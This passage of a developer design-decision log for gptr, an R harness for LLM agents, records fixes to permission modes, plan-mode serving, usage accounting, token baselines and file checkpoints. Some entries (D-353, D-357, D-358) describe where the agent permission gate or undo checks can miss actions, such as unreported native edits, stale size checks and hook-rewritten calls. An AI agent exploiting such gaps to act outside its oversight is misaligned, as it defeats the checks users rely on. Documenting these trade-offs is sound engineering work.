  is the first: every statically flagged `control` call asks in every mode but `yolo`, whichever
  session it targets, and `yolo` runs it without asking (`?gptr_security`). All seven pages now say
  "From model code during a run, `<fn>()` needs an allowing permission decision (a person's, in every
  mode but `yolo`; see gptr_security); otherwise it signals `gptr_error_permission`." The other
  control exports (`gptr_trust()`, `gptr_fork()`, `gptr_init()`, `gptr_doc()`, `gptr_env()`,
  `gptr_login()`, `gptr_logout()`, `gptr_mcp_add()`, `gptr_mcp_remove()`) stay as they are: the
  sentence is on the pages that named the rule, and `?gptr_security` states it for all of them.
- Rule (review #102): `?gptr_mcp_add` says that a server with `"direct"` exposure (also through the
  setting `mcp.exposure`) is connected when a session starts unless its tool list is cached;
  `?gptr_backend` says that `gptr_check()` probes `start()` with a minimal specification and calls
  `cancel(handle)` on its probe handle, while the scheduler uses `handle$cancel()`; `?gptr_adapter`
  lists `sign` and the header-piece form `list("Bearer ", opts$credential)`; `?gptr_env` again says
  that it never prints, logs or returns a value.
- Contract-visible: none (no code change).
- Tests: none (text only); `isolated-check.R document` shows no further change.

## D-334 - Lane E The r tool description points gptr's own setup at discovery; token baselines re-measured (2026-11-02)
- Rule (live finding on the Codex route): asked to "set up an MCP server for this project", a model
  edited `.codex/config.toml`, because nothing it saw said that MCP servers, skills and settings for
  the project are gptr's (`gptr_mcp_add()`, `gptr_init()`, `.gptr/mcp.json`); `peter$search("mcp")`
  was run only after the user corrected it. The sentence the `r` description carries since #100,
  "For harness APIs, ...", now reads "To set up MCP servers, skills or settings in gptr itself, or
  find its APIs, use `peter$search("words")` and `peter$help("gptr")` inside r; ...". It is one rule
  for every preset and route, costs 13 o200k tokens more (55 in all, 42 of them since #100), and
  names no function, so the minimal preset still teaches discovery without loading the API.
- Rule (review #100, baselines): the measured totals move to 1,317 / 2,502 / 2,979 / 3,122 (minimal,
  standard core, all, interactive) and the golden transcripts' prefixes by 13 (the others by up to
  21 more, the drift of earlier merges); the `estimate` block, which had drifted to 3.5% above, is
  re-measured at 1,713 / 2,675 / 3,177 / 3,385, so the 2% and 5% gates bind again. Architecture 7.1,
  7.2 and 12.1 and contract 9.2 and the IC-68 fixture row state the new figures (each was 42 below
  the measurement). A later change to a prompt text re-measures with
  `Rscript --vanilla dev/bench/tokens/run.R --update` and records the figures here or in a D-n.
- Contract-visible: 03 sections 7.1, 7.2 and 12.1; 04 sections 9.2 and the IC-68 fixture row.
- Tests: test-tool-discovery.R "minimal tool declarations teach discovery without loading the API
  documentation"; test-bench-context.R "the measured o200k baselines are pinned" and the 5% estimate
  test; `dev/bench/tokens/run.R --check`.

## D-320 - Fixes 1.0.1 lane C Agent guidance and System 1 inputs (2026-11-02)
- Rule (alias): `{s1}` is written as an R string in every branch (`model = "jev"`, `"clef"`,
  `"ollama/clef-flash"`), and every agent-read hint and help example quotes it. Was the bare `jev`
  (quoted only with `/` or `:`), which agents read as an R object and looked for (`get("jev")`,
  `exists("jev")`) before asking which model to use. A bare `model = jev` still resolves (IC-41).
  The o200k counts are unchanged (`model = jev)` and `model = "jev")` are both 12 tokens in the
  measured phrase; `run.R --check` OK, no `--update`).
- Rule (inputs): a System 1 state is keyed by the context's argument name only when it is named
  (`peter(q, text = x)`: `text`, through `s1_key_name()`); any other input is `input` (`input_1`,
  ... for more; the piped session stays `session`), and a value described from its binding drops
  the `name: ` prefix of `describe_binding()`. Context items carry `named` (contract 7.8). Was the
  expression label (`reviews`, `x`, `feedback_text`, else `input`), which entered the state, the
  "The input is in `...`." sentence and so the cache key: `x = reviews; peter(q, x)` sent every
  request again and could flip answers (0.46 to 0.54). Answers that 1.0.0 recorded for an unnamed
  input no longer match: a live call requests them again, and replay (`GPTR_REPLAY=replay`,
  `replay = "replay"`, R CMD check) stops with `gptr_error_not_recorded` for a provider that is
  not offline until the call runs once with `replay = "auto"`. Naming the input after its 1.0.0
  variable (`peter(q, reviews = reviews)`) reuses the entries of values sent whole, not of described
  ones (probe in progress/fixes-1.0.1/lane-C.md). The Jev and Ollama fixtures name their input
  (`text =`).
- Rule (decision notes): the `documents` section says a note is "recorded as a "## Decision:"
  comment", as the r tool's schema does (was "written as "## Decision: ..."", which models read as
  the note's own format), and `doc_turn_r()` drops a leading `#* decision:` (any case) from the
  note before it adds the marker, so a block holds one "## Decision: " (was "## Decision: ##
  Decision: ..." in Rmd, notebook and Quarto blocks). The o200k static prefixes of standard_all
  and standard_interactive grow by one token (2966 to 2967, 3109 to 3110; within the 2% gate, no
  `--update`).
- Rule (scores): the `system1` section adds "levels = c("low", "high") returns an expected 0-based
  score", and `?peter` `choices,levels,threshold` names the three result types. Was silent on
  `levels`, so agents asked to rate or score used `choices` and hand-coded 1..3. The static
  prefixes grow by 17 o200k tokens (standard_all 2967 to 2984, standard_interactive 3110 to 3127;
  within the 2% gate of 2966 and 3109, no `--update`); the section stays within its 150 budget.
- Rule (ctx$decide): `ctx$decide()` passes `.session` (the ctx's session or its id) only to an
  `s1.decide` service whose formals declare it, as the builtin `s1_decide()` does; a replacement
  with the documented `function(question, x, ...)` gets the call alone. Was `.session` for every
  service (PR #105): a replacement forwarding `...` to `peter()` sent the session as a second
  input, its last answer included, and `function(question, x, choices = NULL)` failed with
  "unused argument".
- Contract-visible: 03 sections 4.1.5, 7.3 (`{s1}`, `documents`, `system1`) and 10.3 NS-4, 04
  sections 7.0 (`s1.decide`), 7.8 (`context`) and 9.3; `?peter` `...` and `choices`,
  `?gptr_prob`, vignette system-one.
- Tests: prompt-sections "{s1} is replaced by the configured System 1 alias, quoted as an R
  string"; northstar's frozen prompt; gptr-gateway "System 1 arguments are refused on a
  conversational route (D-250)"; s1-client "a System 1 request does not depend on how its input
  is spelled (D-320)", "NS-4: if (peter(..., model = judge)) works ..."; s1-route "s1_inputs()
  reads symbols by name ...", "large values are described instead of sent ..."; gptr-capture
  "gateway_context_items() builds the context items ..."; doc-blocks "a note that already
  starts with the Decision marker is not marked twice"; doc-formats' documents text; ext-api
  "ctx$decide() gives .session only to an s1.decide service that declares it". Evidence:
  progress/fixes-1.0.1/lane-C.md.

## D-321 - Fixes 1.0.1 lane C System 1 accounting (2026-11-02)
- Rule (unbilled failures): D-251's sessions-6 rule applies to System 1 attempts: a failed attempt
  that reports no count and whose request was rejected (HTTP status >= 400) or never received
  (`network`, `timeout_connect`) records `input = 0, output = 0` (`s1_failed_usage()`, from
  `s1_failure()` and `s1_outcome()`, so the TypeSafe, Ollama, in-process and emulated paths alike),
  and so does a request the adapter's `build` refuses (never sent). Idle and first-byte timeouts
  and a received reply without usage stay unknown (NA). Was NA for every such attempt since
  PR #105 charged each attempt: one retried 429 made the batch's `meta$usage` and the owning
  session's totals unknown, and a cost limit then named the model as having no prices.
- Rule (workers): a worker's `result` line sums its chat rows only (`worker_outcome()`), and its
  System 1 rows travel in the result file (`s1`); the parent charges each to the proxy session
  (its adapter state's `worker_session`) with the worker's provider, model, route and cost
  (`worker_s1_charge()` through P13's `s1_charge_row()`, a declared `subagent` contract edge of
  `helper-arch.R`). Was one
  summed row priced at the chat model's rates (10,000 decisions of about 300 tokens read as $6.06
  of claude-sonnet-5-5, not about $0.13), and one System 1 row with unknown usage made the whole
  sum NULL, so the parent charged only its estimate.
- Contract-visible: 04 sections 7.13 (owned System 1 usage) and 11.11 (the worker's result).
- Tests: s1-client "an unbilled System 1 failure costs a known zero, as a chat request does
  (D-251)", "bounded rounds resubmit only failed elements ..."; subagent-worker "a worker's
  System 1 rows stay out of its chat usage (D-321)"; subagent-backends "a worker composes native
  typed decisions with provenance and their own charges". Evidence:
  progress/fixes-1.0.1/lane-C.md.

## D-322 - Fixes 1.0.1 lane C Gateway refusals of System 1 and agent arguments (2026-11-02)
- Rule (unknown model): `route_refuse_s1_args()` first resolves a character `model =` that
  `gateway_model_type()` cannot type (`run_model_resolve()`, with the continued session's own
  providers), so a reference that resolves to nothing is `gptr_error_unknown_model` with its
  suggestions. Was "model jev-1.14.0 is conversational, so peter() would start a conversation",
  for the physical id a decision's `meta$model` reports, on the `new`, `nested` and `continue`
  routes (an unresolved model counted as conversational).
- Rule (agent options): a named context dot `backend`, `objects` or `export` whose value is
  character warns `gptr_warning_partial_name` ("`export =` is attached as a context object: it is
  an agent() option, not a peter() argument.", with the `agents = list(<name> = agent(export =
  ...))` form) and stays context (D-251's sessions-5 rule, which keeps named context a feature).
  Other `gptr_agent()` options (`name`, `description`, `file`, ...) are common context names and
  stay quiet. Was silent: an agent's `peter(..., backend = "cli", objects = "d", export = "x")`
  attached the three strings and exported nothing. The orchestration skill now says
  `agent(export = ...)`.
- Contract-visible: 04 sections 2.2 (warnings) and 6.1 (dots), 6.1.1 (the System 1 argument
  refusal); `?peter` details; skill gptr-orchestration.
- Tests: gptr-gateway "System 1 arguments with an unknown model name the unknown model (D-322)",
  "a named dot that names an agent() option warns and stays context (D-322)". Evidence:
  progress/fixes-1.0.1/lane-C.md.

## D-323 - Fixes 1.0.1 lane C Emulated System 1 on Ollama and worker start (2026-11-02)
- Rule (emulation on Ollama): `s1_ready()` prepares an emulation's chat model on an Ollama route
  (`s1_ollama_route()`, the L1 wrapper of `catalog_ollama_route()`) as `run_target()` prepares a
  chat call's (egress check, then `model_prepare()`, which discovers
  only without current evidence), on live calls; replay keeps the preflight alone. Was a
  preflight only, so every new R process failed with "there is no current discovery evidence"
  until `gptr_models(provider = "ollama", refresh = TRUE)`, while a chat call on the same model
  worked.
- Rule (worker start): `backend_worker_start()` keeps the canonical System 1 reference when it
  resolves and ships the setting as written when it is `gptr_error_unknown_model` (a typo, a
  removed local model, an `emulate:` model without catalog rows), so a chat-only worker starts and
  only a decision it asks reports the error. Was an abort of every `agent(backend = "worker")`
  start, naming System 1, although the worker never decided (PR #105).
- Contract-visible: 04 sections 6.1.1 (model preparation) and 11.11 (the `system1` snapshot).
- Tests: s1-emulate "emulation through a local Ollama chat model discovers it as a chat call does
  (D-323)"; "emulation preflights the chat model before any state is serialised or sent" keeps
  `s1_emulate()` itself discovery-free; subagent-backends "workers freeze the effective System 1
  role and its bounded policy". Evidence: progress/fixes-1.0.1/lane-C.md.

## D-324 - Fixes 1.0.1 lane C System 1 batch messages and cache listing (2026-11-02)
- Rule (failure warning): a vectorised call's `s1_errors` warning quotes its most common failure
  message and how many elements it failed ("3 of 3 System 1 elements failed and are NA (3 with:
  System 1 request failed with HTTP 400: ...); see attr(x, "meta")$errors."). Was the count
  alone, so a model-level failure (Ollama's legacy-format 400, a bad key) read as noise while a
  one-element call showed the reason. The NA results and the one warning stay (contract 2.2).
- Rule (launch notice): the cache-miss notice counts both nouns ("1 uncached input (1 request).");
  was "1 uncached inputs".
- Rule (cache listing): `gptr_cache("info")` gives the `s1` row the path `memory` when its
  answers are held in memory only (no `.gptr/`); was a temporary directory with 0 bytes.
- Contract-visible: 04 sections 2.2 (`s1_errors`) and 6.4 (`gptr_cache()`); `?gptr_cache`.
- Tests: s1-route "a vector call's warning quotes its most common failure", "INFRA-18: choices
  give a classed character ..."; s1-composition "decision launch notices identify real cache
  misses ..."; doc-replay "without .gptr/, gptr_cache() counts and clears the System 1 answers in
  memory". Evidence: progress/fixes-1.0.1/lane-C.md.

## D-350 - Fixes 1.0.1 round 2 lane X /skip and /cancel match in any case (2026-11-03)
- Rule (amends 04 `gptr_login()` and the assisted-setup questions): the answers `/skip` and
  `/cancel` are commands in any case and between blanks, at the hidden credential prompt
  (`oauth_ask()`) and at a text question (`ui_questions_via()`); any other answer, `/cancel now`
  included, is an answer. Formerly only the lowercase literal was a command at the hidden prompt
  (`/SKIP`, `/Skip` and `/CANCEL` were stored as the API key and reported stored), and a text
  question took a padded `" /skip "` as its answer.
- Contract-visible: `?gptr_login` (the commands are unchanged; only the matching is wider).
- Tests: test-auth-setup.R "/skip and /cancel at the hidden prompt skip and cancel instead of
  storing a key" and "ordinary text questions can be submitted, skipped and cancelled". Evidence:
  progress/fixes-1.0.1/round2-X.md.

## D-351 - Fixes 1.0.1 round 2 lane X Plan-mode /mcp serve serves read-only r calls (2026-11-03)
- Rule (amends IC-15 and IC-57 for an idle console): `mcp_serve_exec()` puts the
  environment it evaluates in on the call it gates (`call$envir`), and the `plan` policy checks
  `call$envir` before `ctx$envir` for the scratch overlay. A served `r` call of a plan-mode session
  with no run therefore runs in the fresh overlay `mcp_serve_envir()` builds above the session's
  home when every call of its code is known read-only (IC-54) and nothing existing changes; the
  overlay is dropped with the call, so nothing it creates is kept. A write, an edit, a changed
  existing object (`<<-`, `d$x =`) and any call off the allowlist are refused as before. Formerly
  the policy read `ctx$envir`, which at an idle console is the home itself, so the overlay never
  counted and every served `r` call, `value + 1` included, was refused with "plan mode needs a
  scratch environment for r".
- Rule (nested calls): `mcp_serve_r()` hands the served call, not only its risk, to
  `mcp_nested_gate()`, which gives the literal `r` call of a nested `peter$sh`, `bg` or `script`
  the same `envir`; a read-only nested `peter$sh('ls')` therefore runs in a plan-mode served call
  as it does in an in-run plan turn, and a writing one is refused by the plan allowlist. Formerly
  that literal had no environment, so it fell back to the home and the call was refused with the
  same false "plan mode needs a scratch environment for r".
- Contract-visible: `?gptr_mcp_serve` says what plan mode serves.
- Tests: test-mcp-server.R "a fork's served calls evaluate in its overlay; a plan-mode parent
  stays in plan" (`nrow(d)` runs and leaves nothing in the home; `saveRDS()`, `d$x =`, `<<-` and
  `assign()` into the global environment are refused and change nothing) and "a plan-mode served r
  call runs a nested read-only sh call; a writing one is refused". Evidence:
  progress/fixes-1.0.1/round2-X.md.

## D-352 - Fixes 1.0.1 round 2 lane X Refusals say what a person can do (2026-11-03)
- Rule (amends IC-57, the served-denial sentence): `mcp_gate_idle()` alone sets the advice of a
  served call that needs approval: "Ask the user to run it at the R prompt or to allow it with
  gptr_permissions(allow = ...)." and, when any policy leaves the call to a person (`ask_human`:
  level 4, control, the secret guard), "Ask the user to run it at the R prompt."; its console
  notice offers the rule on the same condition. A refusal by
  a policy (plan mode, a deny rule, code off the plan allowlist) keeps the default "Explain what
  you need or choose another approach.", and the answer of a person who declined keeps its own
  text. Formerly `mcp_serve_exec()` appended "To allow it, run it yourself at the R prompt or add
  a rule with gptr_permissions(allow = ...)." to every denial, which no client can do and which
  was false for plan mode and level 4.
- Rule (plan wording): a call that only reads (`categories` is `read`: the `read` tool beyond the
  project or on a protected file, an `r` call that reads from a network) that plan mode denies
  says "plan mode does not run this read: describe what you need from it in your plan instead of
  reading it". It claims no boundary: the `r` tool's level-1 reads beyond the project run, and a
  call with another category (a secret, a write, a command) keeps the general wording. Formerly
  it said "plan mode is read-only: describe this change in your plan instead of performing it",
  which describes a change that is not one; writes and edits keep that wording.
- Contract-visible: IC-57; `?gptr_mcp_serve` ("a note on what a person can do").
- Tests: test-mcp-server.R "a served refusal offers what a person can do, never an allow rule
  that cannot work"; test-perm-gate.R "plan mode says it does not run a read, never that the
  read is a change (D-352)". Evidence: progress/fixes-1.0.1/round2-X.md.

## D-353 - Fixes 1.0.1 round 2 lane Y A CLI turn's files are scanned only when it could write files (2026-11-03)
- Rule (amends D-312's "CLI routes scan every turn"): on claude-cli and codex the turn-end and
  agent-end scans run only after a turn that could write files: a file-capable served call (the
  files checkpointer's before()) or a step outside R, which the Codex adapter reports as an
  informational `tool_execution_start` event (contract 8.5; a native shell command, file edit,
  web search or another server's MCP call) in `auto` or `yolo`: below them Codex runs in its
  read-only sandbox (8.5's mapping), so its own steps cannot write files and a turn of shell
  reads in the default `manual` mode is not scanned. The tracker's `dirty` flag (was `synced`)
  records either; a sync clears it, so the CLI's agent_start sync no longer counts as a reason to
  scan.
  The claude child runs with `--tools ""`, so only served calls mark its turns. API routes are
  unchanged: their per-turn scan follows a file-capable call, as before. D-310, D-311 and D-313
  are unchanged (the CLI agent_start sync, its replacing observations, served-call pre-images).
- Why: every CLI turn was scanned, and in a project of more than 2,000 entries each scan stopped
  early, so a turn that only answered in text or only ran R on objects got a "file coverage"
  item: `/undo` asked "Undo anyway?", the rewind was partial and the next request carried a
  `<rewind>` block, against D-312, `?gptr_rewind` and NEWS 1.0.1 (live retest rt-ckpt, captures
  d1-d5; the azure control and an empty folder rewound fully).
- Trade-off: a native edit is seen only through Codex's own item events, and below `auto` the
  read-only sandbox is trusted to prevent one, as the permission gate already does (IC-78); a CLI
  that edited files without reporting a step would go unrecorded, as for any unscanned path. A
  read-only step in `auto` or `yolo` (a shell read, a web search) is still scanned after. The
  aborted-run case of 8f019d5c is kept, as the informational start precedes the edit.
- Contract-visible: 04 sections 7.16 and 8.5 (the Codex sandbox mapping); 03 section 6.16 Files.
- Tests: ckpt-scan-integration "R-only and text-only turns rewind fully in capped and partially
  scanned projects" (now on API and CLI routes, and the next request has no `<rewind>`), "a CLI
  turn with a step outside R keeps the coverage item of a partial scan"; cli-codex "a Codex
  turn's files are scanned only after a step that can write files (D-353)" (the fake Codex CLI's
  text and codex_shell cases in manual and auto); the IC-65 native-edit tests of ckpt-rewind
  announce their edit with `local_native_step()` (helper-fake.R). Evidence:
  progress/fixes-1.0.1/round2-Y.md.

## D-354 - Fixes 1.0.1 round 2 lane Y Checkpoint messages name what changes, in plain words (2026-11-03)
- Rule (`/undo`): when the preview finds items it cannot restore, the "Undo anyway?" question
  lists the items of the plan, those it cannot restore first, then those it leaves as is or asks
  about (restore `NA`: the RNG state, the locale, a file outside the project), then what it would
  restore or remove; at most 10, then "(+ <n> more)". A file the undo deletes previews as "would
  be removed" (was "would be restored", as objects already read). Was only the items it could
  not restore, so after Peter's approved edit and new file on claude-cli in a large project the
  question showed the "file coverage" row alone.
- Rule (coverage notice, amends D-314's wording): "File undo covers only part of the project
  folder "<name>": the automatic scan stopped early because <reason>, so changes to files it did
  not reach cannot be undone. Files Peter's tools name are backed up before they change." The
  per-turn scan notice names the folder the same way; the name is quoted (`encodeString()`), so
  a name with spaces reads as one. The scan's `reason` is plain words: "the
  folder has more than 2,000 entries", "it ran out of time (gptr.checkpoint_scan_timeout)", "it
  was interrupted", "a folder could not be read", "a path could not be read", "a file name is not
  valid UTF-8", "an error stopped it" (was "entry limit", "time limit", "interrupted",
  "unreadable directory", "unavailable path", "invalid file name", "scan error"). Was the
  absolute root, which a console narrower than the path wrapped mid-word, and internal reasons.
- Contract-visible: the `reason` of a `gptr_rewind(preview = TRUE)` file row (04 section 6.5);
  04 section 7.16 (the notice); the question and the notices are console wording.
- Tests: ckpt-rewind "/undo's question lists what it restores after what it cannot (D-354)",
  "/undo's question shows ten items: unrestorable, left as is, then restored (D-354)";
  ckpt-files "the coverage notice is a console line for the person, once per root", "a request
  that spends gptr.checkpoint_scan_budget says so once per root"; ckpt-scan "the entry
  cap leaves undiscovered files unknown", the time-limit and interrupt cases. Evidence:
  progress/fixes-1.0.1/round2-Y.md.

## D-355 - Fixes 1.0.1 round 2 lane Y Listings keep provider, availability and checked_at whole and first (2026-11-03)
- Rule (`listing_print_lines()`): `provider`, `availability` and `checked_at` join the columns
  placed first and never shortened (name, ref, id, rule, source, visible, trusted, status,
  branch; dates are also never shortened, 7f53fdfb), so at 80 columns they stay in the two column
  groups and numbers such as prices move to "# Other columns:" instead. Free text still gives
  way first, widest first, and never-shortened columns other than identifiers stay capped at 24.
  The never-shortened set is now one list: the placed-first names plus date, created, updated.
- Why: at 120 columns `gptr_models()` cut "advertised (stale)" to "advertised (..." and
  "versa-bedrock" to "versa-be...", and at 80 columns it listed availability and checked_at only
  as "# Other columns", hiding the freshness the 1.0.1 listings promise (live retest rt-disc,
  captures 07, 26, 29).
- Rejected: never shortening every column whose values fit in 24 columns (the first round 2
  fix). It kept short free text such as `gptr_providers()`'s `api` whole at the expense of
  `default_model` and `credential` ("google/gemini-3.8-flash" became "google/gemini-3..." at 80
  columns), and a source or status over 24 characters lost its 24-column floor.
- Rule (footer): the `gptr_models()` footer reads "catalog <date> (<source>), <n> models; refresh
  = TRUE updates it; advertised does not verify access" plus any failed listing, so it is one line
  at 120 columns and two at 80 (`print.gptr_listing()` wraps footers at word boundaries, 41e4c1b0).
  Was 229 characters with a failure, three lines at 80 that split `gptr_models(refresh = TRUE)`.
  `?gptr_models` and the language-models vignette keep the full caveat (inference and billing).
- Contract-visible: none (display copy; the returned data frames are unchanged).
- Tests: listing-print "model listings keep provider, availability and checked_at whole and shown
  (D-355)" (flaky, codex and versa-bedrock shapes at 80 and 120 columns), "at 80 columns free text
  gives way before a long source and model refs (D-355)"; provider-model-discovery
  "the models footer is one line at 120 columns and two at 80 (D-355)". Evidence:
  progress/fixes-1.0.1/round2-Y.md.

## D-356 - P32 A walk reads at most 12.5 million strings (2026-11-16)
- Rule: `env_snap_size()` reads at most `env_size_strings_max` (1.25e7) strings a walk (the walk
  of `shared` has its own): a character vector of length n reads m = min(n, max(budget - read,
  1000)) strings, all while the budget lasts (weight 1, `unique.default(x)` as before), else the
  evenly spaced sample `.subset(x, round(seq(1, n, length.out = m)))` at weight n / m.
  `env_size_chars(st, idx, keep)` counts the distinct strings of fully read vectors once, then each
  sampled string not met before (not among them, not in `keep`, not in an earlier sample) at its
  weight, summed by distinct byte length (no table as long as the longest string);
  `env_size_strings()` is gone. Allocations, pointers, attributes and D-247's part sampling stay
  exact. A walk that sampled returns its bytes with attribute `about` (TRUE).
- Rule: `about` reaches the snapshot (logical column `about` after `bytes`, kept in the size
  store, D-357), `env_fmt_bytes()` (an `about` argument, by default the attribute) and so the
  `<workspace>` and `<workspace_changes>` lines and every `gptr_describe()` header,
  `risk_bytes()` (the overwrite note, "about 99.2 MB") and the undo notes (`ckpt_note()`'s "cannot
  be undone", `ckpt_objects_notes()` from an object row's logical `about`; review fix). Risk
  `sizes`, checkpoint records and `gptr_checkpoints()` stay plain numbers.
- Why: at 8 bytes a pointer the exact part of a sampled object is at least 1e8 bytes, the default
  `gptr.protect_size` and `gptr.undo_capture_max`, so at the defaults no gate or capture decision
  rests on an estimate. T03's list at 300 tables: 1.42 s to 0.27-0.39 s, same bytes (T2).
- Error direction: a sampled string counts n / m times, so with repeats inside a vector or between
  sampled vectors the estimate is at or above the truth in expectation (factor
  w(1 - (1 - 1/w)^c) for weight w and multiplicity c), bounded by "every string distinct". It
  reads far high where a vocabulary is much smaller than its vector but larger than the sample,
  so such an object can ask or miss an in-RAM undo where its true size would not.
- Prototype (Mac, sourced code; dev/bench/perf/p32/ `log-c-1.25e7.txt`, `log-ident.txt`):

| Case | 5e2992b | Budget 1.25e7 | Bytes against the unsampled walk |
|---|---|---|---|
| 15 objects under the budget, with and without `shared`, a 1e8-byte string | | | `identical()` to main |
| T03 list, 1,231 tables / its `shared` walk | 3.78 / 2.99 s | 0.40 / 0.42 s | equal |
| 4e6 distinct strings | 0.90 s | 0.30 s | identical |
| one vector of 5e7 strings | 10.6-14.0 s | 1.7 s | -0.00% |
| 3e7 strings of mixed length | 8.8 s | 1.8 s | +0.00% |
| 300 vectors of 2e4 or 2e6 strings, skewed | 12.0 s | 1.0 s | -0.01% |
| 3 x 2.5e7 data frame with a 1e6-value column | 8.2 s | 2.0 s | +62% |
| 300 vectors drawn from a growing vocabulary | 8.3 s | 0.8 s | +187% |

- Rejected: estimating a vocabulary from collisions in the sample (Chao): reads low on skewed data.
  A budget of 4e6 strings (0.25, 0.6 and 0.7 s for the T03 list, the vectors and the data frame):
  its estimates start at 32 MB of pointers, below the default `gptr.protect_size`.
- Contract-visible: 04 section 7.9 (`env_snapshot()` gains `about`; an estimate reads "about" in
  the workspace and change lines, the overwrite note and the describe header) and the
  `gptr.protect_size` row of section 3.1; 03 section 3.2 `utils-size.R` row; `?gptr_checkpoints`
  (`held_mb` and `disk_mb` are estimates above the budget).
- Tests: utils-size (new: main's bytes for 17 objects and 4 `shared` cases, a 1e8-byte string with
  no large allocation, the read counter at a budget of 1e5, accuracy over the budget, the note and
  the describe header, two no-copy rows); env-snapshot "a sampled size is marked about in its row,
  workspace line and change line (D-356)"; ckpt-objects "a sampled size reads about in both undo
  notes (D-356)"; perm-battery's six `huge` rows re-recorded (decision and level unchanged), then
  the two `huge.change` undo notes ("about 99 MB"). Evidence: progress/P32.md Task 2; progress/P32/evidence/prototype/.

## D-357 - P32 One size per object version (2026-11-16)
- Rule: one store (utils-size.R) keyed by address holds class, shape, fingerprint, bytes, `about`,
  `volatile`, the home's address and an `epoch`, text and numbers only (R4). `env_size_of(x,
  home, facts, fresh)` returns it while class, shape and fingerprint match, else walks once and
  replaces it; a hit or walk lands in the current generation, the end of a sized snapshot drops
  the older one, and so does a `fresh = TRUE` read that finds 5,000 current entries (review fix:
  a session that takes no sized snapshot, served or `.opts$context = "none"`, kept every size it
  read; a snapshot never ages mid-loop, so a workspace of any size keeps its sizes). A walk that met a non-top environment, a closure or an unexpanded compact
  sequence is volatile, and so is a size of an older epoch: served only to a snapshot (`fresh =
  FALSE`) of its home. Readers: `env_snap_rows()`, `risk_binding_leaf()` and `dot_facts()`
  (`fresh = TRUE`); `previous` and `ck$snap` are gone.
- Rule (forget): `env_size_forget()` on exit of `tool_execute_frame()`, `nested_execute()`,
  `mcp_serve_r()` and `mcp_serve_exec()`'s direct run drops, for `r`, the values bound to
  `ckpt_predict()`'s `modify` and `super` names (`envir` up to a top-level environment), and
  starts an epoch after an `unknown` target, a by-reference call (`code_targets()$inplace`: "by
  reference" rows and `[` with `:=`; `byref` unchanged) or a tool not read-only other than write,
  edit, sh, bg, script, jobs (no code in this R process).
- Staleness (the `gptr.protect_size` row): the gate's size of an object that holds no
  environment, closure or compact sequence is the size at its last walk. Code the person runs
  starts an epoch (`env_size_epoch()`): every top-level expression the history log records
  (env-history.R: a session with a kept home and a workspace block) and every console `!code`, so
  the next gate and dots walk again (review fix: `x[500] = strrep("a", 1e7)` at the console kept
  the address and the 64 sampled values, and the gate read 64 KB for 10 MB). The size is stale
  only after an edit in place that keeps the address and the fingerprint and that neither an agent
  call's code nor such an epoch shows: code a callback runs, a top-level expression that failed or
  ran while the history log is off, a user or unlisted function editing by reference. Then the
  stored size (what-if: 156.7 against 178.5 MB) is used until the name is rebound, an agent call
  targets it, or an epoch starts (D-365). Main's gate re-walked and saw it; main's snapshot sizes
  (`previous`) already had this exposure, and a snapshot keeps it. An address reused by a new
  object within two snapshots must also match class, shape and fingerprint to hit; an S4 object's
  fingerprint holds its slots' addresses (review fix: with type, length and address only, `obj@d
  = big`, which keeps the address, and a new object of the class at a reused address hit).
- Contract-visible: 04 section 3.1 `gptr.protect_size` row (the stored size, the staleness), IC-04,
  IC-31, section 7.9 (`env_snapshot()` and `env_view_snapshot()` lose `previous`), sections 7.11
  and 7.16 (`code_targets()` and `ckpt_predict()` gain `inplace`); 03 section 3.2 `utils-size.R`.
- Tests: utils-size (6), env-snapshot (3), agent-dispatch (3), copy-ckpt (1), perm-classify,
  ckpt-objects (`inplace`); perm-battery unchanged. Evidence: progress/P32.md Task 3.

## D-358 - P32 Served calls bind the final risk (2026-11-16)
- Rule: `mcp_serve_exec()` classifies a served call with `call_risk()`, so an invalid or failing
  risk record is level 3 ("unknown") as on the native route; only `r` with no run keeps the
  classifier in the served environment (`call_risk()` reads the run's). When a `tool_call` hook
  changed the input and the idle gate decides, the input is classified again before
  `mcp_gate_idle()` reads it. After the gate `call$risk = d$risk %||% call$risk`, as
  `dispatch_steps()` binds `dec$risk`: the checkpointers, the approved level and the nested gates
  read the final risk.
- Rule (extent): the plan names a run; a non-r tool served with no run is classified by
  `call_risk()` too (it needs no run), so no served record is gated unchecked.
- Why: the checkpointers read the pre-hook risk, so a hook that rewrote a read into file-writing
  code skipped the files checkpointer and `gptr_rewind()` left the file; the idle gate read it
  too, a record without a level was gated at 2 and a failing one ended the request with an
  internal error. IC-53 items 5 and 7.
- Contract-visible: none (the served route meets IC-53 items 5 and 7).
- Tests: test-mcp-server "a served call binds the risk of its final input, with a pump and idle
  (D-358)", "a served tool whose risk record is invalid or fails is gated at level 3 (D-358)";
  perm-battery unchanged; helper-arch.R admits the edge mcp -> `call_risk()`. Evidence:
  progress/P32.md Task 4.

## D-359 - P32 One classification per final input (2026-11-16)
- Rule: `perm_check(call, run, extra = NULL, risk = NULL)`; `perm_decide()` uses `risk %||%
  call_risk()`. `tool_call_hook()` keeps the payload's risk as `call$risk` only when every
  `tool_call` hook record the session sees has a `builtin:` source (`ev_builtin_only()`, read
  before the chain runs; lazy and non-matching records count) and none returned `modify`, else
  NULL; `dispatch_steps()` passes it, `mcp_serve_exec()` classifies a NULL one again for both
  gates. A policy `modify`, nested calls, `opts$gate` and forwarded worker requests classify as
  before. No counter, no state.
- Rule (extent): the idle served gate classifies again after any other hook, not only after a
  changed input (D-358), so a hook that assigns into the home is not gated on the pre-hook risk.
- Why: each call was classified twice on the same input and state (PERF-3: 2 to 1 per call).
- Contract-visible: `perm_check()` gains `risk` (04 section 7.6 `perm_check()` row; IC-04).
- Tests: test-agent-dispatch (2 tests, the forwarded request's count), test-mcp-server (1);
  perm-battery unchanged. Evidence: progress/P32.md Task 5.

## D-360 - P32 The scan budget is per request (2026-11-16)
- Rule (amends D-310's "the scan's own time", D-312's per-turn scan, D-353):
  `gptr.checkpoint_scan_budget` (0.25 s) is the scan time of one request (prompt turn). The
  tracker adds each scan's seconds to `spent`, restarted by the sync that starts a request (its
  first writing call, which always syncs, or a CLI child's `agent_start`). Later calls sync and
  scan while `spent` is within the budget; past it they back up the paths they name and, when a
  call skipped its scan, one scan at `agent_end` records the rest. The next request scans per call
  again. An incomplete scan spends its request's budget at once, without the budget notice
  (per-call scans of a stopped inventory would mark every call partial, D-312). The sticky
  per-turn switch, `walk_secs` and `scanned_turn` go; the notice keeps its once-per-root key.
- Why: 150-700 entries paid two full scans per writing call (0.44 s a call at 600, critic valley
  log), and one slow scan switched the whole session.
- Trade-off (per request, not per scan): small projects keep per-call scans and exact attribution
